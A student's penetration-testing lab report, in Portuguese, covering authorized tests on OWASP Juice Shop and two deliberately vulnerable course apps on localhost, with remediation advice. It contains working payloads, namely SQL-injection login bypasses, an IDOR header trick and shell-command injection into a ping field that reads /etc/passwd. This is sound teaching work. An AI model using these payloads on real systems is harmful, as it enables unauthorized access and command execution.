# Relatório de Execução, Evidências e Achados

### Segurança em Computação - 2026/2 — Prof. Rodolfo da Silva Villaça (UFES / PPGI)

**Grupo:** trabalho individual (autorizado pelo professor)
**Integrante:** Mateus Damaceno Schineider
**Identificador do grupo (GROUP_ID):** 2026230176 (matrícula)
**Data dos testes:** 03/12/2026, 19:16–19:17 (UTC−3)

---

## 1. Identificação e escopo

**Sistemas e versões testados.** São dois sistemas, em três containers, todos publicados só em `127.0.0.1`:

- **OWASP Juice Shop** (porta 3000) — imagem `bkimminich/juice-shop`, digest `sha256:bf5cb00387fe6dee800d8171cd99ede78a9096d59aa88875d39ad48e9558148f`.
- **Aplicações do professor**, construídas do `lab-kit` sobre `node:20-slim` e individualizadas pelo `GROUP_ID`: **SecNote** (porta 4000, Express + `better-sqlite3` em memória) e **NetCheck** (porta 4001, Express + `child_process.exec` chamando o `ping`).

**Ambiente.** Host `macOS 27.2.1` (Apple Silicon) com Docker Desktop (`Docker 29.9.3`, `Compose v5.7.0`); os alvos sobem pelo `docker-compose.yml` do professor. Não montei VM nem usuário dedicado porque não rodei agente autônomo com shell na máquina (Seção 5); tudo saiu do host por `curl` contra o `localhost`.

**Ferramentas.** `curl` em todas as requisições (scripts em [`scripts/`](scripts/)), `jq` e `base64` para abrir o JWT do Juice Shop, e `docker compose` para subir e resetar os alvos. Não usei `nmap` nem proxy (Burp/ZAP): com o código das aplicações do professor em mãos, o `curl` direto era mais simples e fácil de repetir.

**Agente de IA.** Não rodei o agente CAI. Usei um assistente de IA hospedado (Claude, da Anthropic, pelo Claude Code) como apoio para ler o código, levantar hipóteses e organizar scripts e texto. Por ser hospedado, o processo não foi 100% local. Detalhes e limites na Seção 5.

**Divisão do trabalho.** Individual: reconhecimento, execução, validação e redação são meus.

## 2. Execução dos testes (log de evidências)

Todas as tentativas de 03/12/2026, inclusive as que falharam ou deram resultado parcial (em *itálico*). Fiz todas com `curl`, pelos scripts de `scripts/`, que rodaram em lote (por isso o horário se repete). "Evidência" é o arquivo em [`logs/`](logs/).

| Data/hora | Sistema | Ação ou comando testado | Como | Resultado observado | Evidência (anexo) |
|---|---|---|---|---|---|
| 03/12 19:16:59 | Todos | `01_check_alvos.sh` | Manual | Juice Shop 200; banners do SecNote e do NetCheck | `logs/00_check_alvos.txt` |
| 03/12 19:16:59 | SecNote | Login `admin` com senha errada (controle) | Manual | **401** | `logs/secnote_01.txt` |
| 03/12 19:16:59 | SecNote | SQLi `username=admin'--` | Manual | **200**, `id 3`, `role admin` | `logs/secnote_01.txt` |
| 03/12 19:16:59 | SecNote | *SQLi `' OR 1=1--`* | Manual | *200, mas loga como `ana` (user), não como admin* | `logs/secnote_01.txt` |
| 03/12 19:16:59 | SecNote | `username` só com uma aspa | Manual | **500**, erro do SQLite vaza no `detail` | `logs/secnote_01.txt` |
| 03/12 19:16:59 | SecNote | `GET /api/notes` com `x-user-id` 1, 2 e 3, sem login | Manual | **200** nos três; FLAG na nota do id 3 | `logs/secnote_02.txt` |
| 03/12 19:16:59 | NetCheck | `/api/ping` com `127.0.0.1` (controle) | Manual | **200**, ping normal | `logs/netcheck_01.txt` |
| 03/12 19:16:59 | NetCheck | `host=127.0.0.1; whoami` | Manual | `root` no fim do `stdout` | `logs/netcheck_01.txt` |
| 03/12 19:16:59 | NetCheck | *`host=$(id)`* | Manual | *o ping quebra (`ok:false`); só vaza `groups=0(root)` no `stderr`* | `logs/netcheck_01.txt` |
| 03/12 19:16:59 | NetCheck | `host=127.0.0.1; cat /etc/passwd` | Manual | arquivo inteiro no `stdout` | `logs/netcheck_01.txt` |
| 03/12 19:16:59 | NetCheck | `host=; uname -a` | Manual | o ping reclama, mas o `uname` roda (`linuxkit aarch64`) | `logs/netcheck_01.txt` |
| 03/12 19:16:59 | NetCheck | `GET /` e `GET /api/status`, sem auth | Manual | a raiz só cita `/api/ping`; o status dá **200** com dados internos | `logs/netcheck_02.txt` |
| 03/12 19:16:59 | Juice Shop | Login inválido (controle) | Manual | **401** | `logs/juice_01.txt` |
| 03/12 19:16:59 | Juice Shop | SQLi no e-mail: `' OR 1=1--` | Manual | **200**, JWT do admin | `logs/juice_01.txt` |
| 03/12 19:16:59 | Juice Shop | SQLi `admin@juice-sh.op'--` | Manual | **200**, mesmo admin | `logs/juice_01.txt` |
| 03/12 19:16:59 | Juice Shop | `GET /ftp` | Manual | **200**, listagem do diretório | `logs/juice_02.txt` |
| 03/12 19:17:05 | Juice Shop | `GET /ftp/acquisitions.md` | Manual | **200**, documento confidencial | `logs/juice_02.txt` |
| 03/12 19:17:05 | Juice Shop | *`GET /api/Users` sem token* | Manual | *401: o candidato a achado mais forte não funcionou* | `logs/juice_02.txt` |

## 3. Quadro-resumo de achados

| ID | Sistema | Título | CWE / OWASP | Severidade | CVSS 3.1 | Como | Validado |
|---|---|---|---|---|---|---|---|
| JS-01 | Juice Shop | Bypass de login por SQL injection | CWE-89 / A03 | Crítica | 9,1 | Manual | Sim |
| JS-02 | Juice Shop | Documento confidencial em `/ftp` | CWE-552 / A01 | Média | 5,3 | Manual | Sim |
| SEC-01 | SecNote | SQL injection no login | CWE-89 / A03 | Crítica | 9,1 | Manual | Sim |
| SEC-02 | SecNote | IDOR em `/api/notes` | CWE-639 / A01 | Alta | 7,5 | Manual | Sim |
| NET-01 | NetCheck | OS command injection em `/api/ping` | CWE-78 / A03 | Crítica | 9,8 | Manual | Sim |
| NET-02 | NetCheck | `/api/status` interno sem autenticação | CWE-200 / A01 | Média | 5,3 | Manual | Sim |

Todos confirmados por mim com evidência. No Juice Shop são 2, de categorias diferentes (A03 e A01), e só o JS-02 é de 1 estrela; nas aplicações do professor são 4, dois além do mínimo. Categorias do OWASP Top 10:2021; severidade na escala do template, conferida com o CVSS 3.1.

## 4. Achados detalhados

Em cada bloco, o comando é o passo de reprodução e a resposta abaixo dele é o trecho do log de 03/12/2026. O log completo, com cabeçalhos, está no arquivo citado.

### JS-01 — Bypass de login por SQL injection no Juice Shop

- **Sistema / componente:** Juice Shop, `POST /rest/user/login`. Desafio "Login Admin" (2 estrelas).
- **Classificação:** CWE-89 (SQL Injection) / OWASP A03:2021 (Injeção).
- **Severidade:** **Crítica** — viro administrador sem credencial, com uma requisição. `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N` = 9,1.
- **Descrição:** O e-mail do login entra concatenado na consulta SQL. Com `' OR 1=1--` a condição fica sempre verdadeira, a checagem de senha vira comentário e volta o primeiro usuário da tabela, que é o admin.
- **Passos de reprodução:** rodar `scripts/juice_01_sqli_login.sh`, ou o comando abaixo (o mesmo payload funciona na tela de login).
- **Evidência** (03/12/2026 19:16:59, [`logs/juice_01.txt`](logs/juice_01.txt)):

```
$ curl -si -X POST http://127.0.0.1:3000/rest/user/login \
    -H 'Content-Type: application/json' -d '{"email":"'"'"' OR 1=1--","password":"x"}'
HTTP/1.1 200 OK
{"authentication":{"token":"eyJ0eXAiOiJKV1Qi...","bid":1,"umail":"admin@juice-sh.op"}}

# payload do JWT, decodificado com base64:
{"data":{"id":1,...,"email":"admin@juice-sh.op","password":"0192023a...","role":"admin",...}}

# controle: {"email":"naoexiste@x.op","password":"x"}  => 401 "Invalid email or password."
```

- **Impacto:** Acesso administrativo à aplicação sem credencial. O JWT ainda carrega o hash da senha do admin (campo `password`), que pode ser atacado offline.
- **Recomendação:** Consulta parametrizada (*bind parameters*) no login em vez de concatenar o e-mail: o payload passa a ser só um valor e não muda a consulta. E tirar o hash da senha de dentro do JWT.
- **Como foi encontrado:** Manual. É um desafio conhecido; reproduzi por `curl` e conferi o JWT. **Validado manualmente:** sim.

### JS-02 — Documento confidencial exposto em `/ftp` no Juice Shop

- **Sistema / componente:** Juice Shop, `GET /ftp/acquisitions.md`. Desafio "Confidential Document" (1 estrela, o único de 1 estrela deste relatório).
- **Classificação:** CWE-552 (arquivos ou diretórios acessíveis a terceiros) / OWASP A01:2021 (Controle de acesso quebrado). A causa também é de configuração (A05): um diretório interno servido com listagem.
- **Severidade:** **Média** — leitura sem autenticação, mas de arquivos específicos e sem escrita. `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N` = 5,3.
- **Descrição:** A rota `/ftp` lista e entrega, sem login, arquivos que deveriam ser internos (backups, um `.kdbx`, o `acquisitions.md`).
- **Passos de reprodução:** rodar `scripts/juice_02_broken_access.sh`, ou o comando abaixo.
- **Evidência** (03/12/2026 19:17:05, [`logs/juice_02.txt`](logs/juice_02.txt)):

```
$ curl -si http://127.0.0.1:3000/ftp/acquisitions.md
HTTP/1.1 200 OK
Content-Type: text/markdown; charset=UTF-8

# Planned Acquisitions
> This document is confidential! Do not distribute!
Our company plans to acquire several competitors within the next year.

# GET /ftp => 200, lista acquisitions.md, incident-support.kdbx, package.json.bak, ...
```

- **Impacto:** Qualquer visitante baixa um documento marcado como confidencial e enxerga os outros arquivos da pasta.
- **Recomendação:** Desligar a listagem e o acesso público a `/ftp`, guardando os arquivos internos fora da raiz servida pela aplicação, ou atrás de autenticação e autorização por arquivo.
- **Como foi encontrado:** Manual. Desafio conhecido; baixei o arquivo por `curl`. **Validado manualmente:** sim.
- **Descartado:** o mesmo script testa `GET /api/Users` (lista de usuários), que seria um achado mais forte. Respondeu 401 (exige `Authorization`), então não entrou.

### SEC-01 — SQL injection no login do SecNote

- **Sistema / componente:** SecNote, `POST /api/login`.
- **Classificação:** CWE-89 (SQL Injection) / OWASP A03:2021 (Injeção).
- **Severidade:** **Crítica** — login como qualquer usuário, inclusive admin, sem senha e com uma requisição. `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N` = 9,1.
- **Descrição:** A consulta do login é montada por concatenação (`"... WHERE username = '" + username + "' AND password = '" + password + "'"`). Com `admin'--` o resto vira comentário e sobra `WHERE username = 'admin'`.
- **Passos de reprodução:** rodar `scripts/secnote_01_sqli_login.sh`, ou o comando abaixo.
- **Evidência** (03/12/2026 19:16:59, [`logs/secnote_01.txt`](logs/secnote_01.txt)):

```
$ curl -si -X POST http://127.0.0.1:4000/api/login \
    -H 'Content-Type: application/json' -d '{"username":"admin'"'"'--","password":"x"}'
HTTP/1.1 200 OK
{"message":"login bem-sucedido","user":{"id":3,"username":"admin","role":"admin"}}

# controle:   {"username":"admin","password":"errada"} => 401 {"error":"credenciais invalidas"}
# aspa solta: {"username":"'","password":"x"}          => 500 {"error":"erro de banco de dados",
#                                                         "detail":"unrecognized token: \"x'\""}
```

- **Impacto:** Autenticação contornada para qualquer conta. A resposta ainda entrega o `id` do admin (3), que uso no SEC-02, e o erro 500 devolve a mensagem do SQLite, o que ajuda a ajustar o payload.
- **Recomendação:** *Prepared statement* com parâmetros (`db.prepare('... WHERE username = ? AND password = ?').get(u, p)`), como o próprio código já faz nos `INSERT`; e responder erro genérico, sem o `detail` do banco.
- **Como foi encontrado:** Manual. A hipótese veio da leitura do `server.js` (com apoio da IA) e foi confirmada por `curl`. **Validado manualmente:** sim.

### SEC-02 — IDOR em `/api/notes` do SecNote

- **Sistema / componente:** SecNote, `GET /api/notes`.
- **Classificação:** CWE-639 (bypass de autorização por chave controlada pelo usuário) / OWASP A01:2021 (Controle de acesso quebrado).
- **Severidade:** **Alta** — qualquer um lê as notas de qualquer usuário, sem login; não há escrita. `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N` = 7,5.
- **Descrição:** O endpoint decide de quem são as notas pelo header `x-user-id` e não autentica ninguém. Quem escolhe esse valor é o cliente.
- **Passos de reprodução:** rodar `scripts/secnote_02_idor_notes.sh`, ou o comando abaixo.
- **Evidência** (03/12/2026 19:16:59, [`logs/secnote_02.txt`](logs/secnote_02.txt)):

```
$ curl -si http://127.0.0.1:4000/api/notes -H 'x-user-id: 3'
HTTP/1.1 200 OK
{"notes":[{"id":3,"title":"Credenciais do painel interno",
           "body":"FLAG{secnote_admin_sqli_ok_g2026230176}"}]}

# x-user-id: 1 => nota "Lista de compras"     x-user-id: 2 => nota "Ideias de projeto"
```

- **Impacto:** Vazam as notas de todos os usuários, incluindo o segredo do painel interno (a FLAG, que traz o meu `GROUP_ID`).
- **Recomendação:** Tirar a identidade de uma sessão ou token emitido no login e validado no servidor, nunca de um header que o cliente preenche; e filtrar as notas por esse usuário autenticado.
- **Como foi encontrado:** Manual. Vi na leitura do endpoint que ele confia no header e confirmei trocando o `x-user-id`. **Validado manualmente:** sim.

**Encadeamento SEC-01 → SEC-02.** As duas falhas se completam: (1) o SQL injection me loga como admin e a resposta diz que o `id` dele é 3; (2) com esse `id` no header `x-user-id`, o IDOR entrega a nota com a FLAG. Uma falha de injeção e uma de controle de acesso, juntas, levam ao segredo interno em duas requisições. Por honestidade: o IDOR sozinho também chega lá enumerando os ids de 1 a 3; a injeção só tira a tentativa e erro.

### NET-01 — OS command injection no `/api/ping` do NetCheck

- **Sistema / componente:** NetCheck, `POST /api/ping`.
- **Classificação:** CWE-78 (OS Command Injection) / OWASP A03:2021 (Injeção).
- **Severidade:** **Crítica** — execução de comando arbitrário como `root` no container, sem autenticação. `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = 9,8.
- **Descrição:** O campo `host` entra direto na linha de shell `ping -c 1 -W 2 ${host}`, executada com `child_process.exec`. Qualquer metacaractere de shell (`;`, `|`, `&&`, `$()`) injeta comando.
- **Passos de reprodução:** rodar `scripts/netcheck_01_cmd_injection.sh`, ou o comando abaixo.
- **Evidência** (03/12/2026 19:16:59, [`logs/netcheck_01.txt`](logs/netcheck_01.txt)):

```
$ curl -si -X POST http://127.0.0.1:4001/api/ping \
    -H 'Content-Type: application/json' -d '{"host":"127.0.0.1; whoami"}'
HTTP/1.1 200 OK
{"ok":true,"command":"ping -c 1 -W 2 127.0.0.1; whoami",
 "stdout":"PING 127.0.0.1 ... 1 packets transmitted, 1 received ...\nroot\n","stderr":""}

# {"host":"127.0.0.1; cat /etc/passwd"} => stdout traz "root:x:0:0:root:/root:/bin/bash\n..."
# {"host":"$(id)"} (parcial) => ok:false, stderr "ping: groups=0(root): Name or service not known"
```

- **Impacto:** Execução remota de comando como `root` dentro do container: leitura e escrita de arquivos e uso da rede a partir dele. O compose aplica `cap_drop: ALL` e `no-new-privileges`, o que limita o estrago ao container (por isso `S:U`); não tentei sair dele.
- **Recomendação:** Não passar pelo shell: `execFile('ping', ['-c','1','-W','2', host])`, em que o `host` é um único argumento e `;` deixa de ter efeito; e validar o `host` como IP ou hostname antes de chamar.
- **Como foi encontrado:** Manual. A linha do `exec` no `server.js` já indicava (leitura com apoio da IA); confirmei com `whoami` e `/etc/passwd`. **Validado manualmente:** sim.

### NET-02 — Endpoint interno `/api/status` exposto sem autenticação

- **Sistema / componente:** NetCheck, `GET /api/status`.
- **Classificação:** CWE-200 (exposição de informação sensível a ator não autorizado) / OWASP A01:2021 (Controle de acesso quebrado). A causa é a falta de autenticação no endpoint (CWE-306).
- **Severidade:** **Média** — só leitura de informação interna, útil para reconhecimento. `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N` = 5,3.
- **Descrição:** A raiz da API só anuncia o `/api/ping`, mas existe um `/api/status` que responde a qualquer um com um identificador interno do grupo e uma nota de configuração.
- **Passos de reprodução:** rodar `scripts/netcheck_02_status_exposto.sh`, ou o comando abaixo.
- **Evidência** (03/12/2026 19:16:59, [`logs/netcheck_02.txt`](logs/netcheck_02.txt)):

```
$ curl -si http://127.0.0.1:4001/api/status
HTTP/1.1 200 OK
{"service":"netcheck","internal_group_tag":"netcheck-internal-g2026230176",
 "config_note":"modo de diagnostico habilitado para todos os hosts da rede interna"}

# GET / => "NetCheck API - endpoint: POST /api/ping ..." (nao cita /api/status)
```

- **Impacto:** Quem alcança o serviço lê informação interna sem credencial. Sozinho o dano é pequeno, mas serve de reconhecimento para o NET-01.
- **Recomendação:** Exigir autenticação de operador no endpoint ou deixá-lo acessível só em interface interna; esconder a rota da documentação não protege nada.
- **Como foi encontrado:** Manual. Vi a rota no código e confirmei com um `GET`. **Validado manualmente:** sim.

## 5. Uso do agente e das ferramentas

**Declaração.** Eu **não** usei o agente autônomo CAI nos alvos (por isso não há `CAI_TELEMETRY` a declarar). Usei um assistente de IA hospedado (Claude, da Anthropic, pelo Claude Code) como apoio: ler o código do SecNote e do NetCheck, levantar hipóteses de falha e organizar os scripts e este texto. Nenhuma afirmação dele virou achado sem eu reproduzir por `curl` e guardar a saída.

**Por que sem agente.** Primeiro, eu tinha o código das duas aplicações e a falha de cada uma aparecia na leitura; uma reprodução por `curl` é determinística e mais fácil de auditar que a exploração de um modelo, que muda a cada execução. Segundo, o shell do CAI roda sem sandbox na máquina e preferi não correr esse risco. O limite que isso deixa: não tenho medida de como um agente autônomo se sairia nesses alvos, nem do que ele acharia sozinho.

**O que funcionou e o que falhou.** O `curl` reproduziu os seis achados de forma estável, e a leitura do código acertou SEC-01, SEC-02, NET-01 e NET-02 antes do primeiro teste. Não houve vulnerabilidade inventada, mas três previsões não bateram:

- `' OR 1=1--` no SecNote não loga como admin: cai no primeiro registro (`ana`). Quem chega ao admin é `admin'--`.
- `$(id)` no NetCheck não roda limpo: o resultado vira argumento do `ping`, que falha, e só sobra `groups=0(root)` no `stderr`. O `;` é o caminho confiável.
- `GET /api/Users` no Juice Shop não está aberto: respondeu 401. Era o candidato a trocar o JS-02 por algo mais forte.

As três só apareceram porque exigi a saída do comando antes de marcar qualquer coisa como validada.

**Falsos negativos.** É o ponto fraco do método. Só procurei o que a leitura do código sugeria e, no Juice Shop, os dois desafios relatados; não fiz varredura nem fuzzing. Há falhas conhecidas do Juice Shop fora deste relatório, e não posso afirmar que SecNote e NetCheck não tenham outras.

**Tempo e custo.** Uma sessão: cerca de dois minutos para subir os containers e poucos segundos por script. Sem custo de GPU.

**Privacidade.** Com modelo hospedado, trechos do código do professor e das respostas dos alvos passaram por um provedor na nuvem. Num alvo interno de verdade isso seria mandar dado sensível (e a descrição das falhas) para um terceiro, e eu precisaria de modelo local ou de autorização. Aqui o impacto é baixo: os alvos são didáticos, com dados fictícios, e nenhuma chave, `.env` ou segredo foi para o repositório, o relatório ou as evidências.

## 6. Conclusão

Encontrei e validei seis falhas: três de injeção (A03), que derrubam a autenticação do Juice Shop e do SecNote e dão comando como `root` no container do NetCheck, e três de controle de acesso (A01), que expõem notas, um endpoint interno e um documento confidencial. As mais graves estão nas aplicações do professor. As limitações são as da Seção 5: sem agente autônomo, sem varredura e com cobertura pequena do Juice Shop. A recomendação que resume tudo é não confiar em nada que vem do cliente: valor de entrada vai como parâmetro, não como pedaço de SQL ou de linha de shell, e a identidade sai de uma sessão validada no servidor.

---

*Anexos:* logs brutos em [`logs/`](logs/) (saída completa do `curl` para os 6 achados e a checagem dos alvos). Os scripts de [`scripts/`](scripts/) regeneram tudo; ver o [`README.md`](README.md).
